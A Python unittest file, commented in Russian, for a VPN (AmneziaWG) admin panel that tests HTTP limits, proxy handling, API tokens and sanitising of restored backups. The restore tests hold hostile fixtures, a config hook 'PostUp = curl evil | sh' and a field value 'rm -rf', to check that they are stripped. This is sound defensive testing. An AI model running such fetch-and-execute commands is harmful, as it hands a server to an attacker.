"""Проверки HTTP-слоя и восстановления из копии: python3 -m unittest discover tests"""
import os
import socket
import sys
import tempfile
import threading
import unittest
from http.client import HTTPConnection, HTTPMessage
from types import SimpleNamespace
from unittest import mock
from urllib.parse import urlsplit

os.environ.setdefault("DATA_DIR", tempfile.mkdtemp())
os.environ.setdefault("DRY_RUN", "1")
os.environ.setdefault("PANEL_PASSWORD", "test-password")
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from app import awgconf, awgserver, config, panel, web  # noqa: E402
from app.store import Store  # noqa: E402
from app.traffic import Traffic  # noqa: E402
from app.api import auth, backup, external, routing  # noqa: E402

PRIV = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk="
PUB = "HIgo9xNzJMWLKASShiTqIybxZ0U3wGLiUeJ1PKf8ykw="
UPSTREAM = f"""[Interface]
Address = 10.9.0.2/32
PrivateKey = {PRIV}
FwMark = 0x2001
ListenPort = 51820
Jc = 4

[Peer]
PublicKey = {PUB}
AllowedIPs = 0.0.0.0/0
Endpoint = 198.51.100.1:51820
"""


def good_state() -> dict:
    return {
        "routing": {"default": "up:u000001", "rules": [
            {"id": "r_geo", "lists": ["ru"], "outbound": "direct", "enabled": True, "comment": ""}]},
        "upstreams": [{"id": "u000001", "name": "NL", "num": 1, "config": UPSTREAM,
                       "enabled": True, "fallback": "direct", "created": 1.5}],
        "lists": [{"id": "ru", "kind": "country", "source": "ru", "name": "", "count": 10},
                  {"id": "l0a0b0c", "kind": "manual", "source": "203.0.113.0/24", "name": "Офис"}],
        "clients": {PUB: {"outbound": "inherit", "rules_mode": "custom", "note": "x",
                          "rules": [{"lists": ["l0a0b0c"], "outbound": "up:u000001"}]}},
        "keys": {PUB: PRIV},
        "limits": {PUB: {"expires": 1900000000, "quota": 10, "period": "month",
                         "auto_off": "quota:2026-10", "quota_done": "2026-10"}},
        "shares": {"A" * 24: {"pk": PUB, "created": 1.0}},
        "settings": {"list_update_hours": 24, "client_mtu": 1376, "client_dns": ["1.1.1.1"],
                     "telegram": {"enabled": True, "token": "12345:" + "a" * 35, "chat_id": "-100",
                                  "lang": "ru", "events": {"login": False}}},
    }


class ContentLengthTest(unittest.TestCase):
    def test_values(self):
        self.assertEqual(web.content_length({}), 0)
        self.assertEqual(web.content_length({"Content-Length": "10"}), 10)
        for bad, code in (("-1", 400), ("abc", 400), ("1e3", 400), (str(web.MAX_BODY + 1), 413)):
            with self.assertRaises(web.HTTPError) as cm:
                web.content_length({"Content-Length": bad})
            self.assertEqual(cm.exception.code, code, bad)


class ConnectionLimitTest(unittest.TestCase):
    def test_per_ip_and_total(self):
        srv = web.App().serve("127.0.0.1", 0)
        try:
            self.assertTrue(all(srv._take("10.0.0.1") for _ in range(web.MAX_PER_IP)))
            self.assertFalse(srv._take("10.0.0.1"))       # один адрес не займёт всё
            self.assertTrue(srv._take("10.0.0.2"))
            srv._give("10.0.0.1")
            self.assertTrue(srv._take("10.0.0.1"))
            for i in range(web.MAX_CONNECTIONS):
                srv._take(f"10.1.{i // 200}.{i % 200}")
            self.assertFalse(srv._take("10.9.9.9"))       # общий предел
        finally:
            srv.server_close()


class ReverseProxyTest(unittest.TestCase):
    def test_public_origin(self):
        self.assertEqual(config.panel_public_origin("https://Panel.example.com:443/"), "https://panel.example.com")
        self.assertEqual(config.panel_public_origin("http://192.0.2.1:8080/"), "http://192.0.2.1:8080")
        with self.assertRaises(ValueError):
            config.panel_public_origin("http://[2001:db8::1]:8080/")
        for invalid in ("panel.example.com", "https://user@panel.example.com", "https://panel.example.com/panel",
                        "https://panel.example.com:0", "https://panel.example.com?", "https://panel.example.com#"):
            with self.subTest(url=invalid), self.assertRaises(ValueError):
                config.panel_public_origin(invalid)

    def test_links_and_origin_behind_proxy(self):
        origin = "https://panel.example.com"
        with mock.patch.object(config, "PANEL_PUBLIC_URL", origin), mock.patch.object(panel, "BASE", ""):
            self.assertEqual(panel.share_url("example"), origin + "/s/example")
            self.assertEqual(panel.panel_access(), "proxy")
            for value, allowed in ((origin, True), ("http://panel.example.com", False),
                                   ("https://other.example.com", False)):
                req = SimpleNamespace(method="POST", headers={"Host": "127.0.0.1:5831", "Origin": value})
                self.assertEqual(auth.same_origin(req), allowed)

    def test_real_ip_requires_local_proxy(self):
        headers = HTTPMessage()
        headers["X-Real-IP"] = "198.51.100.10"
        h = SimpleNamespace(client_address=("127.0.0.1", 1000), command="POST", headers=headers)
        self.assertEqual(web.Request(h, "/", {}).client_ip, "127.0.0.1")
        self.assertEqual(web.Request(h, "/", {}, proxy=True).client_ip, "198.51.100.10")
        h.client_address = ("198.51.100.20", 1000)
        self.assertEqual(web.Request(h, "/", {}, proxy=True).client_ip, "198.51.100.20")
        h.client_address = ("::ffff:127.0.0.1", 1000)
        headers["X-Real-IP"] = "198.51.100.11"
        self.assertEqual(web.Request(h, "/", {}, proxy=True).client_ip, "127.0.0.1")


class PublicReportTest(unittest.TestCase):
    def test_csv_requires_a_live_bearer_token_and_counts_enabled_groups(self):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        store = Store(os.path.join(directory.name, "state.json"))
        store.mutate(lambda st: st.update(panel_accounts={"anna": {"enabled": True}, "boris": {"enabled": False}}))
        with mock.patch.object(external, "store", store):
            token = external.create_token(SimpleNamespace(json=lambda **_: {"name": "Sheet"}))["token"]
            key = token.split(".", 1)[0]
            self.assertNotIn(token.split(".", 1)[1], repr(store.snapshot()["external_tokens"]))
            listing = external.tokens(None)
            self.assertEqual(listing["tokens"][0]["id"], key)
            self.assertNotIn("digest", listing["tokens"][0])
            other = external.create_token(SimpleNamespace(json=lambda **_: {"name": "Another sheet"}))["token"]
            server = panel.app.serve("127.0.0.1", 0)
            thread = threading.Thread(target=server.serve_forever)
            thread.start()
            client = HTTPConnection("127.0.0.1", server.server_port, timeout=5)
            try:
                path = urlsplit(listing["url"]).path
                self.assertEqual(path, "/s/data/value.csv")
                headers = {"Authorization": f"Bearer {token}"}
                client.request("GET", path, headers=headers)
                response = client.getresponse()
                self.assertEqual((response.status, response.read()), (200, b"1\r\n"))
                self.assertEqual(response.getheader("Content-Type"), "text/csv; charset=utf-8")
                self.assertIsNone(response.getheader("Set-Cookie"))
                store.mutate(lambda st: st["panel_accounts"]["anna"].update(enabled=False))
                client.request("GET", path, headers=headers)
                response = client.getresponse()
                self.assertEqual((response.status, response.read()), (200, b"0\r\n"))
                external.revoke_token(None, key)
                for denied, credentials, status in ((path, {}, 404), (path, headers, 404),
                                                    (panel.app.base + "/api/external/tokens", headers, 401)):
                    client.request("GET", denied, headers=credentials)
                    response = client.getresponse()
                    self.assertEqual(response.status, status)
                    self.assertNotIn(token.encode(), response.read())
                client.request("GET", path, headers={"Authorization": f"Bearer {other}"})
                response = client.getresponse()
                self.assertEqual((response.status, response.read()), (200, b"0\r\n"))
            finally:
                client.close()
                server.shutdown()
                thread.join()
                server.server_close()


class UpstreamKeysTest(unittest.TestCase):
    def test_local_keys_dropped(self):
        pc = awgconf.parse_upstream(UPSTREAM)
        self.assertNotIn("FwMark", pc.setconf)
        self.assertNotIn("ListenPort", pc.setconf)
        self.assertIn("Jc = 4", pc.setconf)


class ListViewTest(unittest.TestCase):
    def test_manual_source_hidden(self):
        self.assertIsNone(routing.list_view({"id": "l1", "kind": "manual", "source": "1.2.3.0/24"})["source"])
        self.assertEqual(routing.list_view({"id": "ru", "kind": "country", "source": "ru"})["source"], "ru")


class RestoreStateTest(unittest.TestCase):
    def test_good_state(self):
        st = backup.clean_backup_state(good_state())
        self.assertEqual([l["id"] for l in st["lists"]], ["ru", "l0a0b0c"])
        self.assertNotIn("count", st["lists"][0])          # статистика пересчитается
        self.assertEqual(st["upstreams"][0]["num"], 1)
        self.assertNotIn("FwMark", awgconf.parse_upstream(st["upstreams"][0]["config"]).setconf)
        self.assertEqual(st["routing"]["default"], "up:u000001")
        self.assertEqual(st["clients"][PUB]["rules"][0]["outbound"], "up:u000001")
        self.assertEqual(st["limits"][PUB]["auto_off"], "quota:2026-10")
        self.assertTrue(st["settings"]["telegram"]["enabled"])
        self.assertFalse(st["settings"]["telegram"]["events"]["login"])

    def bad(self, mutate):
        s = good_state()
        mutate(s)
        with self.assertRaises(web.HTTPError) as cm:
            backup.clean_backup_state(s)
        self.assertEqual(cm.exception.code, 400)

    def test_rejects(self):
        self.bad(lambda s: s["lists"].append({"id": "x y", "kind": "manual", "source": "1.2.3.0/24", "name": "n"}))
        self.bad(lambda s: s["lists"].append({"id": "de", "kind": "country", "source": "fr"}))
        self.bad(lambda s: s["lists"].append(dict(s["lists"][0])))                 # повтор id
        self.bad(lambda s: s["upstreams"][0].__setitem__("num", "1"))
        self.bad(lambda s: s["upstreams"][0].__setitem__("num", 0))
        self.bad(lambda s: s["upstreams"].append({**s["upstreams"][0], "id": "u000002"}))  # тот же номер
        self.bad(lambda s: s["upstreams"][0].__setitem__("config", "[Interface]"))
        self.bad(lambda s: s["upstreams"][0].__setitem__("fallback", "up:u000001"))
        self.bad(lambda s: s["routing"].__setitem__("default", "up:missing"))
        self.bad(lambda s: s["clients"].__setitem__("not-a-key", {}))
        self.bad(lambda s: s["keys"].__setitem__(PUB, "secret"))
        self.bad(lambda s: s["shares"].__setitem__("short", {"pk": PUB}))
        self.bad(lambda s: s["settings"].__setitem__("client_mtu", 9000))
        self.bad(lambda s: s["settings"]["telegram"].__setitem__("token", "x"))
        self.bad(lambda s: s.__setitem__("lists", {}))

    def test_junk_values_cleared(self):
        s = good_state()
        s["limits"][PUB].update(auto_off="rm -rf", quota="lots", period="year")
        s["settings"]["unknown"] = "x"
        st = backup.clean_backup_state(s)
        self.assertEqual(st["limits"][PUB], {"expires": 1900000000, "quota": None, "period": "month",
                                             "auto_off": None, "exp_done": None, "quota_done": "2026-10",
                                            "exp_warned": None, "quota_warned": None})
        self.assertNotIn("unknown", st["settings"])


class ServerFilesTest(unittest.TestCase):
    def conf(self, extra=""):
        sc = awgserver.new_server(PRIV, 47823, "10.8.1.0/24", awgserver.generate_params(True), wan_masq=False)
        return sc.render().replace("[Interface]", "[Interface]\n" + extra, 1)

    def test_hooks_replaced(self):
        files = {"awg0.conf": self.conf("PostUp = curl evil | sh"), "wireguard_psk.key": PRIV + "\n",
                 "clientsTable": '[{"clientId": "%s", "userData": {"clientName": "A"}}]' % PUB}
        sc, out = backup.clean_server_files({"conf": "awg0.conf", "files": files}, "host")
        text = sc.render()
        self.assertNotIn("evil", text)
        self.assertIn("MASQUERADE", text)                 # стандартный NAT панели
        self.assertEqual(set(out), {"wireguard_psk.key", "clientsTable"})
        sc, _ = backup.clean_server_files({"conf": "awg0.conf", "files": files}, "container")
        self.assertNotIn("PostUp", sc.render())

    def test_bad_files(self):
        for files in ({"awg0.conf": "junk"}, {"awg0.conf": self.conf(), "wireguard_psk.key": "nope"}):
            with self.assertRaises(web.HTTPError):
                backup.clean_server_files({"conf": "awg0.conf", "files": files}, "host")


class TrafficRestoreTest(unittest.TestCase):
    def test_junk_dropped(self):
        tr = Traffic(os.path.join(tempfile.mkdtemp(), "t.json"))
        tr.replace({"_v": 2, "clients": {
            "a": {"total": [1, 2], "months": {"2026-10": [1, 2], "bad": [1, 1], "2026-09": ["x", 1]}},
            "b": {"total": [-1, 2]}, "c": "junk"}})
        self.assertEqual(set(tr.data), {"a"})
        self.assertEqual(tr.data["a"]["months"], {"2026-10": [1, 2]})


class TraceIpv6Test(unittest.TestCase):
    """Трассировка: IPv6 в туннеле не маршрутизируется — говорим об этом прямо."""

    class Req:
        def __init__(self, ip):
            self.ip = ip

        def json(self, limit=None):
            return {"ip": self.ip}

    def detail(self, ip, resolver=None):
        import contextlib
        from unittest import mock
        patch = mock.patch.object(socket, "getaddrinfo", resolver) if resolver else contextlib.nullcontext()
        with patch, self.assertRaises(web.HTTPError) as cm:
            routing.trace(self.Req(ip))
        return cm.exception.detail.key

    def test_ipv6_literal(self):
        self.assertEqual(self.detail("2606:4700::1111"), "tr.ipv6")
        self.assertEqual(self.detail("zz:qq"), "err.ip_or_domain")

    def test_aaaa_only_domain(self):
        import socket

        def only_v6(host, port, family=0, *a, **kw):
            if family == socket.AF_INET6:
                return [(socket.AF_INET6, socket.SOCK_STREAM, 6, "", ("2001:db8::1", 0, 0, 0))]
            raise socket.gaierror(-2, "no A")
        self.assertEqual(self.detail("v6only.example", only_v6), "tr.ipv6_only")

        def none(*a, **kw):
            raise socket.gaierror(-2, "nothing")
        self.assertEqual(self.detail("nothing.example", none), "err.ip_or_domain")


if __name__ == "__main__":
    unittest.main()
